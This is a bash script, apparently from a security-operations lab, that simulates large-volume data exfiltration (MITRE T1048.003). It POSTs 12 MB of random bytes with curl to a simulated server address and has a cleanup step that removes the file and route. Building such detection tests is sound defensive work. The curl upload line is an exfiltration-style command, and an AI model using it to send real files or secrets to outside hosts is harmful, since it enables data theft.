#!/usr/bin/env bash
# ATK-012  Large upload to an external server  (T1048.003)
#
# Host: Linux endpoint.   Usage: sudo ./atk-012-data-upload.sh run|cleanup
# Prerequisite: the simulated server on the sensor VM. Uploads 12 MB of random bytes
# (no real data) to the documentation address range.
SCENARIO=ATK-012
# shellcheck source=lib.sh
. "$(dirname "$0")/lib.sh"

WORK=/tmp/soclab-atk012

do_run() {
  add_sim_route
  install -d -m 0700 "$WORK"
  head -c 12000000 /dev/urandom >"$WORK/random.bin"
  curl -sSf --max-time 60 --data-binary @"$WORK/random.bin" "http://$SIM_SERVER_IP/upload" >/dev/null ||
    die "upload failed: is the simulated server running?"
  log "uploaded 12 MB of random bytes"
}

do_cleanup() { rm -rf "$WORK"; del_sim_route; log "removed test data and route"; }

main "$@"
